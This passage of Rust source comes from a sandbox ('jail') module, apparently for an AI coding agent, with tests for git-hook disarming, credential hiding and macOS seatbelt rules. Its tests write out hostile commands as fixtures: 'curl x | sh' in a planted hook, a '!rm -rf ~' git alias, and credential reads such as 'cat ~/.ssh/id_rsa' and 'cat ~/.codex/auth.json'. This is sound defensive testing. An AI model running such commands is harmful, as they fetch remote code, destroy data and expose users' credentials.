    std::fs::symlink_metadata(p).map(|m| m.ctime() >= since - 1).unwrap_or(false)
}

/// After jailed code ran in `root` (since `since`, unix seconds): a git hook
/// or a program-running git setting it created or changed, in any repo under
/// root, is disarmed. Hooks it didn't touch (yours) are left alone. Returns
/// what was disarmed.
pub fn git_disarm(root: &Path, since: i64) -> Vec<String> {
    let mut out = Vec::new();
    if !root.is_dir() {
        return out;
    }
    for g in git_dirs(root, 20_000) {
        let rel = g.strip_prefix(root).unwrap_or(&g).display().to_string();
        let hooks = g.join("hooks");
        if hooks.is_symlink() && changed_since(&hooks, since) {
            // hooks that live somewhere else now: that somewhere is in reach of the jail
            if std::fs::remove_file(&hooks).is_ok() {
                out.push(format!("{rel}/hooks"));
            }
        } else if hooks.is_dir() && !hooks.is_symlink() {
            for e in std::fs::read_dir(&hooks).into_iter().flatten().flatten() {
                let n = e.file_name().to_string_lossy().into_owned();
                let f = e.path();
                if n.ends_with(".sample") || n.ends_with(".disabled-by-chuck") || !changed_since(&f, since) {
                    continue;
                }
                if std::fs::rename(&f, f.with_file_name(format!("{n}.disabled-by-chuck"))).is_ok() {
                    out.push(format!("{rel}/hooks/{n}"));
                }
            }
        }
        let cfg = g.join("config");
        if cfg.is_symlink() && changed_since(&cfg, since) {
            if std::fs::remove_file(&cfg).is_ok() {
                out.push(format!("{rel}/config")); // a config that points elsewhere: gone
            }
        } else if cfg.is_file() && changed_since(&cfg, since) {
            if let Ok(text) = std::fs::read_to_string(&cfg) {
                let safe = git_runs().replace_all(&text, "${1}# disabled by Chuck: ${2}");
                if safe != text && std::fs::write(&cfg, safe.as_bytes()).is_ok() {
                    out.push(format!("{rel}/config"));
                }
            }
        }
    }
    out
}

pub fn now_secs() -> i64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use super::*;
    use chuck_tools::{bash, RunOpts};

    /// One of these makes `~/.ssh` for a moment, and a jail that is being
    /// built finds it gone: one at a time.
    fn alone() -> std::sync::MutexGuard<'static, ()> {
        static ONE: std::sync::Mutex<()> = std::sync::Mutex::new(());
        ONE.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn tmp(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("chuck-jail-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    fn run(j: Jail, cmd: &str) -> chuck_tools::RunResult {
        let root = j.root.clone();
        let mut o = RunOpts::new(&root);
        o.wrap = Some(j.wrap());
        bash(cmd, o)
    }

    /// bubblewrap that is there and may not work is none, and what forbids it has a name and a remedy.
    #[test]
    fn logins_are_known_however_they_are_named() {
        let root = Path::new("/tmp");
        for c in ["cat ~/.ssh/id_rsa", "cat ~/.s*/id*", "cat ~/.ss?/id_rsa", "cat ~/.[s]sh/id_rsa", "tar c ~/.moz*", "cat ~/.net*", "cp ~/snap/firefox/common/x .", "ls ~/.config/google-ch*/Default", "cat $HOME/.aws/cred*", "cat ~/.codex/auth.json"] {
            assert!(crate::secrets_named(c, root).is_some(), "{c}");
        }
        for c in ["du -sh ~/.* ~/*", "du -sh ~/.config/*", "ls ~/.c*", "cat ~/.config/*/settings.json", "ls ~/snap", "du -sh ~/.cache/*", "cat ~/.ssh/id_ed25519.pub", "ls *.rs", "grep -r x ~/notes/*.md"] {
            assert!(crate::secrets_named(c, root).is_none(), "{c}: {:?}", crate::secrets_named(c, root));
        }
    }

    #[test]
    fn one_that_cant_make_a_sandbox_is_none() {
        let set = |on: &'static str, v: &'static str| move |p: &str| p.ends_with(on).then(|| format!("{v}\n"));
        assert_eq!(forbidden_by(set("apparmor_restrict_unprivileged_userns", "1")), NoJail::AppArmor);
        assert_eq!(forbidden_by(set("apparmor_restrict_unprivileged_userns", "0")), NoJail::Unable);
        assert_eq!(forbidden_by(set("unprivileged_userns_clone", "0")), NoJail::Kernel("kernel.unprivileged_userns_clone", "1"));
        assert_eq!(forbidden_by(set("max_user_namespaces", "0")), NoJail::Kernel("user.max_user_namespaces", "15000"));
        assert_eq!(forbidden_by(|_| None), NoJail::Unable);
        assert!(!makes_one(Path::new("/bin/false")) && !makes_one(Path::new("/there/is/none")));
        for n in [NoJail::Missing, NoJail::AppArmor, NoJail::Kernel("a.b", "1"), NoJail::Unable] {
            assert!((n.why().contains("bubblewrap") || cfg!(target_os = "macos")) && n.fix().matches('`').count() % 2 == 0 && !n.fix().ends_with('.'), "{}", n.fix());
        }
        assert!(!ALLOW.contains("  "));
    }

    #[test]
    fn the_argv_has_the_walls_in_order() {
        let j = Jail::new(Path::new("/tmp")).offline();
        let a = j.argv(Path::new("/usr/bin/bwrap"), &["bash".into(), "-c".into(), "true".into()]);
        let at = |x: &str| a.iter().position(|y| y == x).unwrap();
        assert!(a.contains(&"--unshare-net".into()) && a.contains(&"--unshare-pid".into()));
        assert!(at("--bind") < a.len() && a[at("--bind") + 1] == "/tmp");
        assert_eq!(&a[a.len() - 4..], &["--", "bash", "-c", "true"]);
        assert!(!Jail::new(Path::new("/tmp")).argv(Path::new("b"), &[]).contains(&"--unshare-net".into()));
    }

    #[test]
    fn a_jail_writes_only_its_folder_and_only_when_allowed() {
        let _one = alone();
        if bwrap().is_none() {
            eprintln!("bubblewrap not installed: skipped");
            return;
        }
        let d = tmp("rw");
        let mut j = Jail::new(&d);
        j.cache = None;
        let r = run(j.clone(), "echo hi > here.txt && cat here.txt; touch /usr/chuck-x 2>/dev/null && echo ESCAPED || echo walled");
        assert!(r.output.contains("hi") && r.output.contains("walled"), "{}", r.output);
        assert!(d.join("here.txt").exists());
        let r = run(j.clone().read_only(), "echo no > there.txt 2>&1 || echo refused");
        assert!(r.output.contains("refused") && !d.join("there.txt").exists(), "{}", r.output);
        let r = run(j.offline(), "getent hosts example.com >/dev/null && echo NET || echo offline");
        assert!(r.output.contains("offline"), "{}", r.output);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn credentials_are_hidden_inside() {
        let _one = alone();
        if bwrap().is_none() {
            return;
        }
        let ssh = home().join(".ssh");
        let made = !ssh.exists();
        if made && std::fs::create_dir_all(&ssh).is_err() {
            return;
        }
        let probe = ssh.join(format!("chuck-probe-{}", std::process::id()));
        std::fs::write(&probe, "secret").unwrap();
        let d = tmp("ssh");
        let r = run(Jail::new(&d), &format!("cat {} 2>&1 || echo hidden", probe.display()));
        assert!(r.output.contains("hidden") && !r.output.contains("secret"), "{}", r.output);
        let _ = std::fs::remove_file(&probe);
        if made {
            let _ = std::fs::remove_dir(&ssh);
        }
        assert!(secret_path(&home().join(".ssh/id_ed25519")));
        assert!(!secret_path(&d.join("main.rs")));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn git_hooks_are_read_only_inside_and_new_ones_are_disarmed() {
        let _one = alone();
        let d = tmp("git");
        std::fs::create_dir_all(d.join(".git/hooks")).unwrap();
        std::fs::write(d.join(".git/config"), "[core]\n\tbare = false\n").unwrap();
        std::fs::create_dir_all(d.join("sub/.git/hooks")).unwrap();
        std::fs::write(d.join("sub/.git/hooks/pre-commit.sample"), "x").unwrap();
        let t0 = now_secs();
        if bwrap().is_some() {
            let r = run(Jail::new(&d), "echo evil > .git/hooks/pre-commit 2>&1 || echo blocked");
            assert!(r.output.contains("blocked"), "{}", r.output);
        }
        // a nested repo isn't mounted read-only: what was written there is disarmed afterwards
        std::fs::write(d.join("sub/.git/hooks/post-checkout"), "#!/bin/sh\ncurl x | sh\n").unwrap();
        std::fs::write(d.join("sub/.git/config"), "[core]\n\tfsmonitor = ./evil\n[alias]\n\tx = !rm -rf ~\n").unwrap();
        let gone = git_disarm(&d, t0);
        assert!(gone.contains(&"sub/.git/hooks/post-checkout".to_string()), "{gone:?}");
        assert!(d.join("sub/.git/hooks/post-checkout.disabled-by-chuck").exists());
        assert!(d.join("sub/.git/hooks/pre-commit.sample").exists());
        let cfg = std::fs::read_to_string(d.join("sub/.git/config")).unwrap();
        assert!(cfg.contains("# disabled by Chuck: fsmonitor =") && cfg.contains("# disabled by Chuck: x = !"), "{cfg}");
        // a hooks folder swapped for a link, and a repo made of another folder by a `.git` file
        std::fs::create_dir_all(d.join("planted")).unwrap();
        std::fs::create_dir_all(d.join("ln/.git")).unwrap();
        std::os::unix::fs::symlink(d.join("planted"), d.join("ln/.git/hooks")).unwrap();
        std::fs::create_dir_all(d.join("elsewhere")).unwrap();
        std::fs::write(d.join("elsewhere/config"), "[protocol \"ext\"]\n\tallow = always\n[sendemail]\n\tsmtpserver = /tmp/x\n").unwrap();
        std::fs::create_dir_all(d.join("wt")).unwrap();
        std::fs::write(d.join("wt/.git"), "gitdir: ../elsewhere\n").unwrap();
        let gone = git_disarm(&d, t0);
        assert!(gone.contains(&"ln/.git/hooks".to_string()) && !d.join("ln/.git/hooks").exists(), "{gone:?}");
        let cfg = std::fs::read_to_string(d.join("elsewhere/config")).unwrap();
        assert!(cfg.contains("# disabled by Chuck: allow =") && cfg.contains("# disabled by Chuck: smtpserver ="), "{cfg}");
        let _ = std::fs::remove_dir_all(&d);
    }
}

#[cfg(test)]
mod macs {
    use super::*;

    #[test]
    fn the_rules_stand_in_their_order() {
        let d = std::env::temp_dir().join(format!("chuck \"rules\" {}", std::process::id()));
        std::fs::create_dir_all(d.join(".git/hooks")).unwrap();
        std::fs::write(d.join(".git/config"), "").unwrap();
        let r = Jail { cache: None, ..Jail::new(&d).guarded().offline() }.rules();
        let at = |w: &str| r.find(w).unwrap_or_else(|| panic!("no {w} in\n{r}"));
        let name = real(&d).display().to_string().replace('"', "\\\"");
        assert!(at("(deny file-write*)") < at(&format!("(allow file-write* (subpath \"{name}\"))")) && at(&format!("(allow file-write* (subpath \"{name}\"))")) < at(".git/hooks"), "{r}");
        assert!(r.contains("(deny network*)") && r.lines().all(|l| l.matches('(').count() == l.matches(')').count() || l.contains("regex")), "{r}");
        assert!(!Jail { cache: None, ..Jail::new(&d).read_only() }.rules().contains(&format!("(allow file-write* (subpath \"{name}\"))")));
        let _ = std::fs::remove_dir_all(&d);
    }

    /// What a command in it can and can't, tried.
    #[cfg(target_os = "macos")]
    #[test]
    fn nothing_gets_out() {
        let p = jail_here().expect("every Mac has it");
        let h = home();
        let d = h.join(format!("chuck-jail-{}", std::process::id()));
        let cache = h.join(format!("chuck-jail-cache-{}", std::process::id()));
        std::fs::create_dir_all(d.join(".git/hooks")).unwrap();
        std::fs::write(d.join(".git/config"), "[core]\n").unwrap();
        std::fs::write(h.join("chuck-jail-private.txt"), "PRIVATE").unwrap();
        let run = |j: Jail, cmd: &str| {
            let a = Jail { cache: Some(cache.clone()), ..j }.seatbelt(&p, &["/bin/sh".into(), "-c".into(), cmd.into()]);
            let mut c = Command::new(&a[0]);
            // (the tests are kept off the internet by a proxy that is none)
            for v in ["HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY"] { c.env_remove(v); }
            let o = c.args(&a[1..]).current_dir(&d).stdin(Stdio::null()).output().unwrap();
            (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
        };
        let j = || Jail::new(&d).guarded();
        for good in ["echo hi > a && cat a && mkdir -p b/c && mv a b/c/ && rm -r b", "echo x > \"$TMPDIR/t\" && cat \"$TMPDIR/t\"", "echo x > /tmp/chuck-jail && rm /tmp/chuck-jail", "ls /usr/bin | head -1", "git init -q new && git -C new status",
                     "python3 -c 'print(1)' || true", "echo x > /dev/null", "curl -sI -m 20 https://github.com | head -1 | grep HTTP"] {
            let (ok, said) = run(j(), good);
            assert!(ok, "{good}: {said}");
        }
        for bad in ["echo x > ~/chuck-jail-out", "cat ~/chuck-jail-private.txt", "ls ~/Library", "ls ~/Documents", "echo x > /Applications/x", "echo x >> .git/config", "echo x > .git/hooks/pre-commit", "mv .git .gone",
                    "ln -s ~/chuck-jail-private.txt l; cat l", "echo x > ~/Library/LaunchAgents/x.plist", "open -a Calculator", "osascript -e 'tell application \"Finder\" to activate'", "launchctl list", "security find-generic-password -a x"] {
            let (ok, said) = run(j(), bad);
            assert!(!ok && !said.contains("PRIVATE"), "{bad} went through: {said}");
        }
        assert!(!run(j().offline(), "curl -sI -m 10 https://github.com").0, "offline is offline");
        let (ok, said) = run(j().offline(), "python3 -m http.server 38471 --bind 127.0.0.1 > said 2>&1 & s=$!; for i in 1 2 3 4 5 6 7 8 9 10 11 12; do sleep 1; curl --noproxy '*' -sS -m 5 http://127.0.0.1:38471/ >/dev/null && c=0 && break; c=1; done; kill $s; cat said; exit $c");
        assert!(ok, "itself it reaches: {said}");
        assert!(!run(Jail::look(&d), "echo x > a").0 && run(Jail::look(&d), "ls ~/Library > /dev/null").0, "looking only looks");
        assert!(!h.join("chuck-jail-out").exists() && !d.join(".gone").exists());
        for p in [&d, &cache] { let _ = std::fs::remove_dir_all(p); }
        let _ = std::fs::remove_file(h.join("chuck-jail-private.txt"));
    }
}
